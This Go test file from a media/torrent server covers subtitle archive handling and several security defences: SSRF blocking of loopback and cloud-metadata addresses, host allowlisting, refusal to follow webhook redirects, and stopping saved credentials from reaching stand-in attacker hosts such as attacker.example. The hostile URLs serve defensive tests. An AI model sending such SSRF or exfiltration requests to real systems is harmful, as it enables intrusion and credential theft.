package server

import (
	"archive/zip"
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"io"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"strings"
	"sync/atomic"
	"testing"

	"github.com/jpillora/cloud-torrent/internal/netpolicy"
)

func buildTestSubtitleZip(t *testing.T, files map[string]string) []byte {
	t.Helper()
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	for name, content := range files {
		w, err := zw.Create(name)
		if err != nil {
			t.Fatal(err)
		}
		if _, err := io.WriteString(w, content); err != nil {
			t.Fatal(err)
		}
	}
	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}

func TestUnpackOnlineSubtitleArchiveRanksChineseTracks(t *testing.T) {
	rawZip := buildTestSubtitleZip(t, map[string]string{
		"__MACOSX/._Movie.chs.srt": "garbage",
		"01-English.srt":           "1\n00:00:01,000 --> 00:00:03,000\nEnglish line\n",
		"02-Traditional.cht.srt":   "1\n00:00:01,000 --> 00:00:03,000\n繁體中文\n",
		"03-Movie.chs&eng.ass":     "[Script Info]\nScriptType: v4.00+\n[Events]\nFormat: Layer, Start, End, Style, Name, MarginL, MarginR, MarginV, Effect, Text\nDialogue: 0,0:00:01.00,0:00:03.00,Default,,0,0,0,,简体双语字幕\n",
		"04-Movie.chs.forced.srt":  "1\n00:00:01,000 --> 00:00:03,000\nForced\n",
	})
	unpacked, format, err := unpackOnlineSubtitleArchive(rawZip, "srt")
	if err != nil {
		t.Fatalf("unpack failed: %v", err)
	}
	if format != "ass" {
		t.Fatalf("expected bilingual .ass track to win, got format=%q content=%q", format, string(unpacked))
	}
	if !strings.Contains(string(unpacked), "简体双语字幕") {
		t.Fatalf("expected Simplified bilingual content, got %q", string(unpacked))
	}
}

func TestServeOnlineSubtitleSavePersistsUTF8Sidecar(t *testing.T) {
	s := testServer(t)
	dlDir := s.engine.Config().DownloadDirectory
	videoRel := "Sample.Movie.2026.mkv"
	if err := os.WriteFile(filepath.Join(dlDir, videoRel), []byte("fake-mkv"), 0o644); err != nil {
		t.Fatal(err)
	}

	srtBody := "1\r\n00:00:01,000 --> 00:00:04,000\r\n你好世界\r\n"
	s.remote = &http.Client{Transport: roundTripFunc(func(r *http.Request) (*http.Response, error) {
		return &http.Response{
			StatusCode: http.StatusOK,
			Header:     http.Header{"Content-Type": {"text/plain; charset=utf-8"}},
			Body:       io.NopCloser(strings.NewReader(srtBody)),
			Request:    r,
		}, nil
	})}
	token := s.registerSubtitleDownloadToken("https://dl.opensubtitles.org/sub/12345.srt", "srt", "dl.opensubtitles.org")

	saveOnce := func() (int, string, string) {
		payload := `{"id":"` + token + `","path":"` + videoRel + `","langCode":"zh-CN"}`
		req := httptest.NewRequest(http.MethodPost, "/api/subtitles/save", strings.NewReader(payload))
		rec := httptest.NewRecorder()
		s.serveSubtitlesAPI(rec, req, "save")
		var resp struct {
			SavedPath string `json:"savedPath"`
			FileName  string `json:"fileName"`
		}
		_ = json.Unmarshal(rec.Body.Bytes(), &resp)
		return rec.Code, resp.SavedPath, resp.FileName
	}

	code1, saved1, name1 := saveOnce()
	if code1 != http.StatusOK || name1 != "Sample.Movie.2026.zh-CN.srt" {
		t.Fatalf("first save failed: code=%d saved=%q name=%q", code1, saved1, name1)
	}
	disk1, err := os.ReadFile(filepath.Join(dlDir, saved1))
	if err != nil || !strings.Contains(string(disk1), "你好世界") || strings.Contains(string(disk1), "\r\n") {
		t.Fatalf("saved sidecar content unexpected: err=%v content=%q", err, string(disk1))
	}

	// Second save must not clobber existing sidecar; should increment to .2.srt.
	code2, saved2, name2 := saveOnce()
	if code2 != http.StatusOK || name2 != "Sample.Movie.2026.zh-CN.2.srt" || saved2 == saved1 {
		t.Fatalf("second save should allocate unique filename: code=%d saved=%q name=%q", code2, saved2, name2)
	}
}

func TestOutboundProxyValidationMaskingAndSave(t *testing.T) {
	if _, err := validateOutboundProxyURL("ftp://127.0.0.1:21"); err == nil {
		t.Fatal("expected ftp scheme to be rejected")
	}
	if _, err := validateOutboundProxyURL("http://proxy.local/path"); err == nil {
		t.Fatal("expected proxy URL with path/missing port to be rejected")
	}
	clean, err := validateOutboundProxyURL("SOCKS5H://alice:s3cr3t@127.0.0.1:1080")
	if err != nil || clean != "socks5h://alice:s3cr3t@127.0.0.1:1080" {
		t.Fatalf("expected valid socks5h URL, got clean=%q err=%v", clean, err)
	}
	masked := maskOutboundProxyPreview(clean)
	if strings.Contains(masked, "s3cr3t") || !strings.Contains(masked, "alice:") || !strings.Contains(masked, "127.0.0.1:1080") {
		t.Fatalf("expected password to be masked, got %q", masked)
	}

	s := testServer(t)
	post := func(body string) *httptest.ResponseRecorder {
		req := httptest.NewRequest(http.MethodPost, "/api/integrations", strings.NewReader(body))
		rec := httptest.NewRecorder()
		s.serveIntegrations(rec, req)
		return rec
	}

	if rec := post(`{"outboundProxy":"socks5h://bob:pass123@127.0.0.1:1080"}`); rec.Code != http.StatusOK {
		t.Fatalf("save outboundProxy failed: %d %s", rec.Code, rec.Body.String())
	} else if strings.Contains(rec.Body.String(), "pass123") || !strings.Contains(rec.Body.String(), "127.0.0.1:1080") {
		t.Fatalf("response leaked password or omitted preview: %s", rec.Body.String())
	}

	if rec := post(`{"clearOutboundProxy":true}`); rec.Code != http.StatusOK {
		t.Fatalf("clear outboundProxy failed: %d %s", rec.Code, rec.Body.String())
	} else if s.effectiveOutboundProxy() != "" {
		t.Fatalf("expected empty outbound proxy after clear, got %q", s.effectiveOutboundProxy())
	}
}

func TestChineseMetadataNegativeCooldownShortCircuitsRepeatedMisses(t *testing.T) {
	s := testServer(t)
	s.CatalogPath = filepath.Join(t.TempDir(), "catalog.json")
	var calls atomic.Int32
	fetch := func(context.Context) (chineseMetadataEntry, error) {
		calls.Add(1)
		return chineseMetadataEntry{}, errors.New("TMDB metadata: provider host cooling down")
	}

	if _, err := s.loadChineseMetadataKey(context.Background(), "tt9999999", fetch); err == nil {
		t.Fatal("expected cooldown error")
	}
	if _, err := s.loadChineseMetadataKey(context.Background(), "tt9999999", fetch); err == nil {
		t.Fatal("expected cached cooldown error")
	}
	if got := calls.Load(); got != 1 {
		t.Fatalf("expected second request during cooldown to short-circuit, got %d upstream calls", got)
	}

	s.clearChineseMetadataFailures()
	if _, err := s.loadChineseMetadataKey(context.Background(), "tt9999999", fetch); err == nil {
		t.Fatal("expected error after clearing negative cache")
	}
	if got := calls.Load(); got != 2 {
		t.Fatalf("expected retry after clearChineseMetadataFailures, got %d calls", got)
	}
}

func TestNotificationWebhookDoesNotFollowRedirects(t *testing.T) {
	s := testServer(t)
	var redirectTargetHit atomic.Int32
	s.remote = &http.Client{Transport: roundTripFunc(func(r *http.Request) (*http.Response, error) {
		if r.URL.Host == "evil.example" {
			redirectTargetHit.Add(1)
		}
		return &http.Response{
			StatusCode: http.StatusFound,
			Header:     http.Header{"Location": {"https://evil.example/steal"}},
			Body:       io.NopCloser(strings.NewReader("")),
			Request:    r,
		}, nil
	})}
	err := s.sendGenericWebhook(context.Background(), "https://hooks.example.com/notify", "top-secret", notificationEvent{
		Event: "download.completed",
		Title: "Test",
	})
	if err == nil {
		t.Fatal("expected 302 redirect on webhook POST to return non-2xx error")
	}
	if redirectTargetHit.Load() != 0 {
		t.Fatal("webhook POST followed redirect and leaked signature to redirect target")
	}
}

func TestOutboundProxyEnforcesNetpolicyOnInitialAndRedirectTargets(t *testing.T) {
	var proxyHits atomic.Int32
	proxySrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		proxyHits.Add(1)
		if r.URL.Hostname() == "8.8.8.8" {
			http.Redirect(w, r, "http://169.254.169.254/latest/meta-data/", http.StatusFound)
			return
		}
		w.WriteHeader(http.StatusOK)
		_, _ = io.WriteString(w, "unexpected-proxy-reach")
	}))
	defer proxySrv.Close()

	client, err := newRemoteHTTPClient(proxySrv.URL)
	if err != nil {
		t.Fatalf("newRemoteHTTPClient(%q): %v", proxySrv.URL, err)
	}
	defer client.CloseIdleConnections()

	// Direct requests to loopback/metadata/internal/obfuscated targets must fail before reaching proxy.
	for _, bad := range []string{
		"http://127.0.0.1:8080/secret",
		"http://169.254.169.254/latest/meta-data/",
		"http://localhost:8080/",
		"http://metadata.google.internal/",
		"http://0177.0.0.1/",
	} {
		resp, err := client.Get(bad)
		if resp != nil {
			resp.Body.Close()
		}
		if !errors.Is(err, netpolicy.ErrDisallowedDestination) {
			t.Fatalf("expected ErrDisallowedDestination for %q through proxy, got %v", bad, err)
		}
	}
	if got := proxyHits.Load(); got != 0 {
		t.Fatalf("proxy received %d requests for disallowed initial destinations", got)
	}

	// Redirect from an allowed public target to cloud metadata must be blocked before reaching proxy a second time.
	resp, err := client.Get("http://8.8.8.8/start")
	if resp != nil {
		resp.Body.Close()
	}
	if !errors.Is(err, netpolicy.ErrDisallowedDestination) {
		t.Fatalf("expected redirect to metadata IP through proxy to fail with ErrDisallowedDestination, got %v", err)
	}
	if got := proxyHits.Load(); got != 1 {
		t.Fatalf("expected exactly 1 proxy hit (initial public target only), got %d", got)
	}

	// SOCKS5 and SOCKS5H clients must also reject private/metadata destinations before dialing.
	for _, proxyURL := range []string{"socks5://127.0.0.1:1", "socks5h://127.0.0.1:1"} {
		sc, err := newRemoteHTTPClient(proxyURL)
		if err != nil {
			t.Fatalf("newRemoteHTTPClient(%q): %v", proxyURL, err)
		}
		r, err := sc.Get("http://169.254.169.254/latest/meta-data/")
		if r != nil {
			r.Body.Close()
		}
		sc.CloseIdleConnections()
		if !errors.Is(err, netpolicy.ErrDisallowedDestination) {
			t.Fatalf("%s failed to block metadata target with ErrDisallowedDestination: %v", proxyURL, err)
		}
	}

	// applyOutboundProxy must keep updating across proxy transitions and not be mistaken for a mock transport.
	s := testServer(t)
	s.remote = remoteClient()
	s.integrationsMu.Lock()
	s.integrations.OutboundProxy = proxySrv.URL
	s.integrationsMu.Unlock()
	s.applyOutboundProxy()
	if s.usesMockHTTPTransport() {
		t.Fatal("proxied transport must not be treated as a mock test transport")
	}
	if _, ok := s.httpClient().Transport.(*publicHostRoundTripper); !ok {
		t.Fatalf("expected *publicHostRoundTripper after enabling HTTP proxy, got %T", s.httpClient().Transport)
	}
	s.integrationsMu.Lock()
	s.integrations.OutboundProxy = ""
	s.integrationsMu.Unlock()
	s.applyOutboundProxy()
	if _, ok := s.httpClient().Transport.(*http.Transport); !ok {
		t.Fatalf("expected *http.Transport after clearing proxy, got %T", s.httpClient().Transport)
	}
}

func TestASSRTDownloadURLAllowlistAndTokenSanitization(t *testing.T) {
	for _, bad := range []string{
		"http://169.254.169.254/latest/meta-data/",
		"https://evil.example/sub.srt",
		"http://dl.assrt.net/123.srt",
		"https://dl.assrt.net:8443/123.srt",
		"https://user:pass@dl.assrt.net/123.srt",
		"https://assrt.net.evil.example/123.srt",
	} {
		if _, ok := allowedASSRTDownloadURL(bad); ok {
			t.Fatalf("expected %q to be rejected by allowedASSRTDownloadURL", bad)
		}
	}
	for _, good := range []string{
		"https://dl.assrt.net/123.srt",
		"https://file0.assrt.org/sub.zip",
	} {
		if _, ok := allowedASSRTDownloadURL(good); !ok {
			t.Fatalf("expected %q to be accepted by allowedASSRTDownloadURL", good)
		}
	}

	s := testServer(t)
	s.integrationsMu.Lock()
	s.integrations.ASSRTAPIToken = "ASSRT_SUPER_SECRET_TOKEN"
	s.integrationsMu.Unlock()

	var evilHit atomic.Int32
	s.remote = &http.Client{Transport: roundTripFunc(func(r *http.Request) (*http.Response, error) {
		if r.URL.Hostname() == "api.assrt.net" && strings.Contains(r.URL.Path, "/detail") {
			return &http.Response{
				StatusCode: http.StatusOK,
				Header:     http.Header{"Content-Type": {"application/json"}},
				Body:       io.NopCloser(strings.NewReader(`{"status":0,"sub":{"subs":[{"url":"http://169.254.169.254/secret","filelist":[{"f":"a.srt","url":"https://evil.example/steal.srt"}]}]}}`)),
				Request:    r,
			}, nil
		}
		evilHit.Add(1)
		return nil, errors.New("should not be reached")
	})}
	if _, _, err := s.downloadASSRTSubtitle(context.Background(), "42"); err == nil {
		t.Fatal("expected disallowed ASSRT download host to be rejected")
	}
	if evilHit.Load() != 0 {
		t.Fatal("disallowed ASSRT download host was fetched")
	}

	// Transport error must never echo the ASSRT token from the query string.
	s.remote = &http.Client{Transport: roundTripFunc(func(r *http.Request) (*http.Response, error) {
		return nil, &url.Error{Op: "Get", URL: r.URL.String(), Err: errors.New("connection refused")}
	})}
	if _, _, err := s.downloadASSRTSubtitle(context.Background(), "42"); err == nil || strings.Contains(err.Error(), "ASSRT_SUPER_SECRET_TOKEN") {
		t.Fatalf("ASSRT detail error leaked token or was nil: %v", err)
	}
	if _, err := s.searchASSRTSubtitles(context.Background(), "Inception"); err == nil || strings.Contains(err.Error(), "ASSRT_SUPER_SECRET_TOKEN") {
		t.Fatalf("ASSRT search error leaked token or was nil: %v", err)
	}
}

func TestProxyIntegrationTestDoesNotReflectRawTransportErrors(t *testing.T) {
	s := testServer(t)
	req := httptest.NewRequest(http.MethodPost, "/api/integrations/test", strings.NewReader(`{"provider":"proxy","url":"http://127.0.0.1:1"}`))
	rec := httptest.NewRecorder()
	s.serveIntegrationsTest(rec, req)
	if rec.Code != http.StatusBadGateway {
		t.Fatalf("expected 502 from unreachable proxy test, got %d: %s", rec.Code, rec.Body.String())
	}
	body := rec.Body.String()
	for _, leak := range []string{"127.0.0.1", "connect:", "connection refused"} {
		if strings.Contains(strings.ToLower(body), leak) {
			t.Fatalf("proxy test leaked raw transport error %q: %s", leak, body)
		}
	}
}

func TestCustomIndexerOriginBindingAndErrorRedaction(t *testing.T) {
	s := testServer(t)
	var seenHost, seenQuery, seenCookie string
	var failNext atomic.Bool
	s.remote = &http.Client{Transport: roundTripFunc(func(r *http.Request) (*http.Response, error) {
		seenHost = r.URL.Host
		seenQuery = r.URL.RawQuery
		seenCookie = r.Header.Get("Cookie")
		if failNext.Load() {
			return nil, &url.Error{Op: "Get", URL: r.URL.String(), Err: errors.New("dial tcp: connection refused")}
		}
		return &http.Response{
			StatusCode: http.StatusOK,
			Header:     http.Header{"Content-Type": {"application/xml"}},
			Body:       io.NopCloser(strings.NewReader(`<?xml version="1.0"?><rss version="2.0"><channel></channel></rss>`)),
			Request:    r,
		}, nil
	})}

	// Save a custom Torznab indexer with write-only API key and Cookie.
	savePayload := `{
		"upsertCustomIndexer": {
			"name": "Trusted Torznab",
			"kind": "torznab",
			"url": "https://trusted.example/api",
			"apiKey": "SUPER_SECRET_INDEXER_KEY",
			"cookie": "session=SUPER_SECRET_COOKIE",
			"enabled": true
		}
	}`
	recSave := httptest.NewRecorder()
	s.serveIntegrations(recSave, httptest.NewRequest(http.MethodPost, "/api/integrations", strings.NewReader(savePayload)))
	if recSave.Code != http.StatusOK {
		t.Fatalf("save custom indexer failed: %d %s", recSave.Code, recSave.Body.String())
	}
	var saved integrationsResponse
	if err := json.Unmarshal(recSave.Body.Bytes(), &saved); err != nil || len(saved.CustomIndexers) != 1 {
		t.Fatalf("unexpected saved custom indexers: %v %+v", err, saved.CustomIndexers)
	}
	indexerID := saved.CustomIndexers[0].ID

	// 1. Testing with saved ID + DIFFERENT origin must NOT forward stored APIKey or Cookie.
	testEvilBody, _ := json.Marshal(map[string]any{
		"provider": "custom-indexer",
		"id":       indexerID,
		"kind":     "torznab",
		"url":      "https://attacker.example/collect",
	})
	recEvil := httptest.NewRecorder()
	s.serveIntegrationsTest(recEvil, httptest.NewRequest(http.MethodPost, "/api/integrations/test", bytes.NewReader(testEvilBody)))
	if seenHost != "attacker.example" {
		t.Fatalf("expected request to attacker.example, got %q", seenHost)
	}
	if strings.Contains(seenQuery, "SUPER_SECRET_INDEXER_KEY") || strings.Contains(seenCookie, "SUPER_SECRET_COOKIE") {
		t.Fatalf("saved credentials exfiltrated to cross-origin URL: query=%q cookie=%q", seenQuery, seenCookie)
	}

	// 2. Testing with saved ID + SAME origin (different path) MUST still reuse saved credentials.
	seenHost, seenQuery, seenCookie = "", "", ""
	testSameBody, _ := json.Marshal(map[string]any{
		"provider": "custom-indexer",
		"id":       indexerID,
		"kind":     "torznab",
		"url":      "https://trusted.example/api/v2",
	})
	recSame := httptest.NewRecorder()
	s.serveIntegrationsTest(recSame, httptest.NewRequest(http.MethodPost, "/api/integrations/test", bytes.NewReader(testSameBody)))
	if recSame.Code != http.StatusOK {
		t.Fatalf("same-origin test failed: %d %s", recSame.Code, recSame.Body.String())
	}
	if !strings.Contains(seenQuery, "SUPER_SECRET_INDEXER_KEY") || seenCookie != "session=SUPER_SECRET_COOKIE" {
		t.Fatalf("expected same-origin test to reuse stored credentials, got query=%q cookie=%q", seenQuery, seenCookie)
	}

	// 3. Transport failure on test must NEVER reflect apikey/passkey in HTTP 502 response.
	failNext.Store(true)
	recFail := httptest.NewRecorder()
	s.serveIntegrationsTest(recFail, httptest.NewRequest(http.MethodPost, "/api/integrations/test", bytes.NewReader(testSameBody)))
	if recFail.Code != http.StatusBadGateway {
		t.Fatalf("expected 502 on failed custom indexer test, got %d", recFail.Code)
	}
	if strings.Contains(recFail.Body.String(), "SUPER_SECRET_INDEXER_KEY") || strings.Contains(recFail.Body.String(), "apikey=") {
		t.Fatalf("custom indexer test 502 leaked API key: %s", recFail.Body.String())
	}

	// 4. Updating an existing indexer's URL to a DIFFERENT origin must clear previously saved credentials.
	updatePayload, _ := json.Marshal(map[string]any{
		"upsertCustomIndexer": map[string]any{
			"id":      indexerID,
			"name":    "Moved Indexer",
			"kind":    "torznab",
			"url":     "https://moved.example/api",
			"enabled": true,
		},
	})
	recUpd := httptest.NewRecorder()
	s.serveIntegrations(recUpd, httptest.NewRequest(http.MethodPost, "/api/integrations", bytes.NewReader(updatePayload)))
	if recUpd.Code != http.StatusOK {
		t.Fatalf("update custom indexer failed: %d %s", recUpd.Code, recUpd.Body.String())
	}
	cfg := s.getIntegrations()
	if cfg.CustomIndexers[0].APIKey != "" || cfg.CustomIndexers[0].Cookie != "" {
		t.Fatalf("expected stored secrets to be cleared on origin change, got apiKey=%q cookie=%q", cfg.CustomIndexers[0].APIKey, cfg.CustomIndexers[0].Cookie)
	}
}

func TestNotificationTransportErrorsNeverLeakCredentials(t *testing.T) {
	s := testServer(t)
	s.remote = &http.Client{Transport: roundTripFunc(func(r *http.Request) (*http.Response, error) {
		return nil, &url.Error{Op: "Post", URL: r.URL.String(), Err: errors.New("dial tcp: i/o timeout")}
	})}

	savePayload := `{
		"notifications": {
			"enabled": true,
			"webhookUrl": "https://secret-hook.example.com/WEBHOOK_SECRET_PATH",
			"webhookSecret": "HMAC_SECRET_111",
			"telegramBotToken": "123456:TG_SECRET_TOKEN_999",
			"telegramChatId": "998877",
			"barkUrl": "https://api.day.app/BARK_SECRET_KEY_888",
			"feishuWebhookUrl": "https://open.feishu.cn/open-apis/bot/v2/hook/FEISHU_SECRET_HOOK_777",
			"wecomWebhookUrl": "https://qyapi.weixin.qq.com/cgi-bin/webhook/send?key=WECOM_SECRET_KEY_666"
		}
	}`
	recSave := httptest.NewRecorder()
	s.serveIntegrations(recSave, httptest.NewRequest(http.MethodPost, "/api/integrations", strings.NewReader(savePayload)))
	if recSave.Code != http.StatusOK {
		t.Fatalf("save notifications failed: %d %s", recSave.Code, recSave.Body.String())
	}

	recTest := httptest.NewRecorder()
	s.serveNotificationsTest(recTest, httptest.NewRequest(http.MethodPost, "/api/integrations/notifications/test", nil))
	if recTest.Code != http.StatusBadGateway {
		t.Fatalf("expected 502 from failing notification channels, got %d: %s", recTest.Code, recTest.Body.String())
	}
	body := recTest.Body.String()
	for _, secret := range []string{
		"WEBHOOK_SECRET_PATH",
		"secret-hook.example.com",
		"HMAC_SECRET_111",
		"TG_SECRET_TOKEN_999",
		"BARK_SECRET_KEY_888",
		"FEISHU_SECRET_HOOK_777",
		"WECOM_SECRET_KEY_666",
		"api.telegram.org",
	} {
		if strings.Contains(body, secret) {
			t.Fatalf("notification test response leaked secret %q: %s", secret, body)
		}
	}
}
